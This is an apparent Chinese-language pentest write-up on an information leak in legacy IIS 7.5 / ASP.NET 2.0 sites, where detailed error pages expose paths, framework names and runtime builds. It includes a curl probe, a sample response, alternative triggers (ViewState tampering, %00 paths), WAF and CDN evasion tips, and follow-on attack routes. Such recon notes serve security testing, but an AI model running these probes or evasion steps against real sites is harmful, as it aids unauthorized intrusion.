# ASP.NET 2.0 遗留站点：根请求即 500 YSOD 泄露绝对路径 / 编译临时目录 / 自研框架 / 运行时版本

## 1. 前置条件（缺一不可）

1. 站点是 **IIS 7.5 + ASP.NET 2.0.50727**（响应头 `Server: Microsoft-IIS/7.5`、`X-AspNet-Version: 2.0.50727`）。
2. `web.config` 里 `<customErrors mode="Off"/>`（或等价配置），即详细错误对远程匿名用户可见。
3. 根路径（Default.aspx / Global 初始化）会去读一个**站点外部的数据/配置文件**，而该文件在生产机上不存在 → 未处理异常直接冒到 HTTP 500。
4. 无任何认证要求，匿名 GET 即可。

## 2. 请求

```bash
TARGET=http://<HOST>/
curl -sk --noproxy '*' -m 25 -D- \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  -H 'Accept: */*' \
  "$TARGET" -o ysod.html -w "HTTP=%{http_code} SIZE=%{size_download}\n"
```

实测响应（脱敏后）：

```
HTTP/1.1 500 Internal Server Error
Cache-Control: private
Content-Length: 4850
Content-Type: text/html; charset=utf-8
Server: Microsoft-IIS/7.5
X-AspNet-Version: 2.0.50727
X-Powered-By: ASP.NET

<title>“/”应用程序中的服务器错误。</title>
...
<title>未能找到路径“E:\upload\<OTHER_SITE>\GameVer\15.txt”的一部分。</title>
说明: 执行当前 Web 请求期间，出现未经处理的异常。请检查堆栈跟踪信息，以了解有关该错误以及代码中导致错误的出处的详细信息。
异常详细信息: System.IO.DirectoryNotFoundException: 未能找到路径“E:\upload\<OTHER_SITE>\GameVer\15.txt”的一部分。
源错误:
行 0: ...
源文件: c:\Windows\Microsoft.NET\Framework64\v2.0.50727\Temporary ASP.NET Files\root\a54e5fa9\8d0b65e9\App_Web_mhlbwgv3.0.cs    行号: 0
堆栈跟踪:
[DirectoryNotFoundException: ...]
   TopWebCore.Business.TopPageBase.OnError(EventArgs e) +66
   ...
版本信息: Microsoft .NET Framework 版本:2.0.50727.8806; ASP.NET 版本:2.0.50727.8762

<!--
此错误页可能包含敏感信息，因为 ASP.NET 通过 <customErrors mode="Off"/> 被配置为显示详细错误消息。
请考虑在生产环境中使用 <customErrors mode="RemoteOnly"/>。-->
```

## 3. 判据（全部满足才算成立）

1. 状态码 **500**，`Server: Microsoft-IIS/7.5`，`X-AspNet-Version: 2.0.50727`，`X-Powered-By: ASP.NET`。
2. 正文量级 4–6 KB，`<title>` 是「未能找到路径“<盘符>:\...\xxx.txt”的一部分」一类 IO 异常文案。
3. 出现 `System.IO.DirectoryNotFoundException`（或 `FileNotFoundException`）。
4. 出现编译临时目录：`c:\Windows\Microsoft.NET\Framework64\v2.0.50727\Temporary ASP.NET Files\root\<h1>\<h2>\App_Web_<name>.0.cs`。
5. 堆栈里出现站点自研命名空间（本例 `TopWebCore.Business.TopPageBase.OnError`）——这是最有价值的指纹。
6. 页尾 HTML 注释明确写着 `customErrors mode="Off"`。

一条 grep 出全部证据：

```bash
grep -aoE '未能找到路径[^<]*|System\.IO\.[A-Za-z]+|源文件: [^<]*|TopWebCore\.[A-Za-z.]+|Microsoft \.NET Framework 版本:[0-9.]+|ASP\.NET 版本:[0-9.]+|customErrors[^<]*' ysod.html | sort -u
```

## 4. 根路径不报错时的替代触发

按顺序单发（每次间隔 ≥5s，避免前置 WAF 频控）：

1. `GET /<random>.aspx` —— 不存在的页面，若 httpErrors 也 Detailed 会回 404 详细页。
2. `GET /<random>/` —— 触发目录不存在异常。
3. `POST` 空体到任意 `.aspx` —— 触发参数/模型绑定异常。
4. 页面有 `__VIEWSTATE` 时，篡改一个字节再提交 —— 触发 `Validation of viewstate MAC failed` 的 YSOD（注意：这类异常**不**等于可反序列化 RCE，MAC 强制时到此为止）。
5. 带非法 `Request.Path` 字符（如 `%00`、超长段）触发 `HttpException`。

## 5. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 500 但只有「运行时错误 / 服务器错误」通用页 | `customErrors=On` 或 `RemoteOnly` 且判定为本机 | 放弃详细页路线，仅保留 `X-AspNet-Version` 做版本指纹 |
| 返回 200/自定义错误页、没有 IIS 头 | 前置 openresty/nginx/WAF 改写了 5xx | 解析源站 IP，用 `curl --resolve <host>:80:<ip>` 或直连 + `Host:` 头绕开 CDN |
| 连接超时 / 证书错误 | 走了系统代理或 HTTPS 自签 | `--noproxy '*'`，HTTPS 加 `-k` |
| 根路径 200 无异常 | 首页不依赖外部文件 | 走第 4 节的替代触发 |
| 只有 404 没有堆栈 | 站点是预编译且 `httpErrors` 也配了 custom | 改打 `.ashx`/`.asmx`/WebAPI 路由，找未捕获异常点 |

## 6. 影响与边界（别把情报当入口）

- 泄露内容：站点绝对路径（`<盘符>:\upload\...`）、ASP.NET 编译临时目录与 `App_Web_*.cs` 名、自研框架命名空间、.NET/ASP.NET 精确构建号、业务数据文件命名规律（如 `GameVer\15.txt`）。
- 等级：**low / 情报级**。未取得文件读取、命令执行、数据库访问或管理入口。
- 可复用的下一步：
  - 用绝对路径推测站点根/上传目录，再验目录穿越或备份文件是否可读（需另行验证）；
  - 用 `TopWebCore.*` 命名空间搜同框架的其他资产与后台入口；
  - 用 `App_Web_*.cs` 存在性判断是否为预编译站点（影响 ViewState/反序列化路线选择）。
  - 若 `customErrors=Off` 同时出现在带 `__VIEWSTATE` 的页面，再按 ViewState 篡改 → MAC 是否强制的判据走一遍。
